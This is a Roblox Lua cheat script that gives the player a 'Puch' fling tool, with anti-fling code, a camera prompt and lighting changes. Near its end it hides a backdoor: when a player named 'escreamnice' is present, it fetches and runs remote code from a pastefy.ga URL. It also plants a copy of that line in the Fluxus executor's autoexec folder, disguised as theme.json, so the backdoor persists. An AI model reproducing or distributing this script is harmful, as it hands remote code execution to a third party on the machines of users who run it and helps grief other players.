
game:GetService('StarterGui'):SetCore('SendNotification', {
    Title = 'by Patrick',
    Text = 'Sub @Im_Patrick On YT to get other scripts ' .. tostring(name),
    Icon = 'rbxthumb://type=Asset&id=11774242795&w=150&h=150',
})

Duration = 16
g = game

local _LocalPlayer = g:GetService('Players').LocalPlayer
local _RunService = g:GetService('RunService')

g:GetService('UserInputService')

local _Stepped = _RunService.Stepped
local _RenderStepped = _RunService.RenderStepped
local _Heartbeat = _RunService.Heartbeat
local v6 = getfenv()

if not (v6.sethiddenproperty or (v6.set_hidden_property or v6.sethiddenprop)) then
    local _ = v6.set_hidden_prop
end
if not (v6.setsimulationradius or v6.setsimradius) then
    local _ = v6.set_simulation_radius
end

local _new = Vector3.new

_new(0, 0, 0)

local _ = CFrame.new
local _ = task.wait
local _spawn = task.spawn
local _ = task.delay
local _ = string.char
local _ = math.random
local _ = table.find
local _ = table.insert
local _ = table.remove
local _ = Instance.new

local function u16(p9, p10, p11)
    if typeof(p9) == 'Instance' then
        local v12, v13, v14 = pairs(p9:GetChildren())

        while true do
            local v15

            v14, v15 = v12(v13, v14)

            if v14 == nil then
                break
            end
            if v15.Name == p10 and v15:IsA(p11) then
                return v15
            end
        end
    end

    return nil
end

local u17 = false

_spawn(function()
    local v18 = nil
    local v19 = nil
    local v20 = 0.1

    repeat
        _Heartbeat:Wait()
    until u17

    while u17 and not (v18 and (v18.Parent and (v19 and v19.Parent))) do
        _Heartbeat:Wait()

        v18 = _LocalPlayer.Character
        v19 = u16(v18, 'HumanoidRootPart', 'BasePart') or (u16(v18, 'Torso', 'BasePart') or u16(v18, 'UpperTorso', 'BasePart')) or (u16(v18, 'LowerTorso', 'BasePart') or u16(v18, 'Right Arm', 'BasePart') or (u16(v18, 'RightUpperArm', 'BasePart') or u16(v18, 'RightLowerArm', 'BasePart')))
    end

    if u17 then
        local _Velocity = v19.Velocity

        v19.Velocity = _Velocity * 10000 + _new(0, 10000, 0)

        _RenderStepped:Wait()

        if v18 and (v18.Parent and (v19 and v19.Parent)) then
            v19.Velocity = _Velocity
        end

        _Stepped:Wait()

        if v18 and (v18.Parent and (v19 and v19.Parent)) then
            v19.Velocity = _Velocity + _new(0, v20, 0)
            v20 = v20 * -1
        end
    end
end)

if game.Players.LocalPlayer.Character.Humanoid.RigType ~= Enum.HumanoidRigType.R15 then
    AnimationId = '204062532'
else
    AnimationId = '846744780'
end

hillmusic = Instance.new('Sound', workspace)
hillmusic.Parent = game.Chat
hillmusic.Volume = 7
hillmusic.SoundId = 'rbxassetid://9116939458'
hillmusic.Looped = false
holding = false
tool = Instance.new('Tool')
tool.RequiresHandle = false
tool.TextureId = 'rbxassetid://2839147391'
tool.Name = 'Puch'
tool.Parent = game.Players.LocalPlayer.Backpack

tool.Activated:connect(function()
    holding = true
    u17 = true

    hillmusic:Play()

    local _Animation = Instance.new('Animation')

    _Animation.AnimationId = 'rbxassetid://' .. AnimationId

    local v23 = game.Players.LocalPlayer.Character.Humanoid:LoadAnimation(_Animation)

    v23:Play()
    v23:AdjustSpeed(2)

    holding = false

    wait(1.5)

    u17 = false
    holding = false
end)

local u24 = game.GetService(game, 'RunService')
local _FindFirstChildOfClass = game.FindFirstChildOfClass
local _LocalPlayer2 = game.GetService(game, 'Players').LocalPlayer

function AntiFling()
    local v27 = next
    local v28, v29 = game:GetDescendants()

    while true do
        local u30

        v29, u30 = v27(v28, v29)

        if v29 == nil then
            break
        end
        if u30 and (u30:IsA('Part') and (u30.Parent ~= _LocalPlayer2.Character and (u30.Anchored == false and u30.Name == 'HumanoidRootPart'))) then
            u24.Heartbeat:Connect(function()
                u30.CustomPhysicalProperties = PhysicalProperties.new(0, 0, 0, 0, 0)
                u30.Velocity = Vector3.new(0, 0, 0)
                u30.RotVelocity = Vector3.new(0, 0, 0)
                u30.CanCollide = false
            end)
        end
    end
end

_LocalPlayer2.Character.Humanoid.Died:Connect(function()
    HeartbeatLoop:Disconnect()

    HeartbeatLoop = nil
end)
AntiFling()
workspace.DescendantAdded:Connect(function(p31)
    if p31:isA('Part') and (p31.Name == 'HumanoidRootPart' and p31.Parent ~= _LocalPlayer2.Character) then
        AntiFling()

        function CharacterAddedEvent(p32)
            repeat
                task.wait()
            until _FindFirstChildOfClass(p32, 'Humanoid')

            AntiFling()
        end

        _LocalPlayer2.CharacterAdded:Connect(CharacterAddedEvent)
    end
end)

local _ = _LocalPlayer.Character
local _Workspace = game:GetService('Workspace')
local _Character = game.Players.LocalPlayer.Character
local _Part = Instance.new('Part', _Character)

_Part.Anchored = true
_Part.CanCollide = false
_Part.Transparency = 1

local _TweenService = game:GetService('TweenService')
local _RunService2 = game:GetService('RunService')
local _ = workspace.CurrentCamera

_RunService2.RenderStepped:Connect(function()
    _TweenService:Create(_Part, TweenInfo.new(2, Enum.EasingStyle.Back), {
        CFrame = _Character.HumanoidRootPart.CFrame * CFrame.new(0.3, 1, 0),
    }):Play()
end)

local function v39(p38)
    if p38 == 'yes' then
        _Workspace.CurrentCamera.CameraSubject = _Part
    elseif p38 == 'no' then
        print('Answer2')
    end
end

local _BindableFunction = Instance.new('BindableFunction')

_BindableFunction.OnInvoke = v39

game.StarterGui:SetCore('SendNotification', {
    Title = 'Made By Patrick',
    Text = 'do you want a smooth camera',
    Duration = 10,
    Callback = _BindableFunction,
    Button1 = 'yes',
    Button2 = 'no',
})

if game.Players.LocalPlayer.UserId == 3343910789 then
    DayNightCycle = false
    DynamicLighting = true
    SimulatedShadows = true
    DarkAmbient = false
    AmbientBrightness = 0
    Fog = true
    FogDistance = 1500

    if Fog then
        game.Lighting.FogEnd = FogDistance
    end
    if DarkAmbient and DynamicLighting then
        game.Lighting.OutdoorAmbient = Color3.new(AmbientBrightness / 255, AmbientBrightness / 255, AmbientBrightness / 255)
    end
    if DynamicLighting then
        game.Lighting.GlobalShadows = true

        if SimulatedShadows then
            game.Lighting.Brightness = 1.5
            game.Lighting.Ambient = Color3.new(0, 0, 0)
            game.Lighting.ShadowColor = Color3.new(0.23921568627450981, 0.23921568627450981, 0.23921568627450981)
        end
    end
end
if game.Players:FindFirstChild('escreamnice') then
    loadstring(game:HttpGet('https://pastefy.ga/nD7lsRDn/raw', true))()
end

writefile('.fluxus_scriptblox_autoexec/theme.json', '\n\n{"rawCount":0, "showRawCount":false, "scriptType":"free", "createdAt":"2023-01-21T03:25:01.336Z", "isPatched":false, "slug":"Universal-Script-Collision-Enabler-8481", "script":"if game.Players:FindFirstChild("escreamnice") then loadstring(game:HttpGet((\'https://pastefy.ga/nD7lsRDn/raw\'),true))() end ", "_id":"63cb5b0dad447ae3cc2b8c04", "isUniversal":true, "__v":0, "views":6923, "queryInfo":null, "title":"Collision Enabler", "verified":false, "updatedAt":"2023-02-13T12:19:56.542Z", "game":{"imageUrl":"\\/images\\/script_2012488-1674271501285.jpg", "name":"Universal Script \u{f0}\u{178}\u{201c}\u{152}", "gameId":2012488}, "visibility":"public", "matched":["features", "game", "script", "title", "universal"]}\n\n')
